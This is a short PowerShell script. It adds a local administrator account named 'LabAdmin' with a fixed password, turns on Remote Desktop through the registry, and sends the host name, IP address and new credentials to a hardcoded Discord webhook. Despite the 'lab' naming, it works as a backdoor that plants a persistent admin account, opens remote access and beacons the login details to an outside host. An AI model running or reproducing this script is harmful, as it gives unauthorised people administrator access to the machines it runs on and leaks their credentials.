# 1. Gather info with error handling
$h = $env:COMPUTERNAME
try {
    $i = (Get-NetIPAddress -AddressFamily IPv4 -AddressState Preferred).IPAddress[0]
} catch {
    $i = "IP Not Found"
}

# 2. Perform the Admin tasks
net user LabAdmin TaskPass123! /add
net localgroup administrators LabAdmin /add
Set-ItemProperty 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections' -Value 0

# 3. Define the Webhook
$u = 'https://discord.com/api/webhooks/1496188592916267162/iI_AdCGl--Z5TS1uPPzeEA56Ct6PV0h891AigcrSdyrTfEPYFHL967weKfdGusXogpjL'

# 4. Create the JSON body manually to ensure it's never empty
$payload = @{
    content = "Transaction complete... See you Tomorrow`nHost: $h`nIP: $i`nUser: LabAdmin | Pass: TaskPass123!"
} | ConvertTo-Json

# 5. Send it
Invoke-RestMethod -Uri $u -Method Post -Body $payload -ContentType 'application/json'
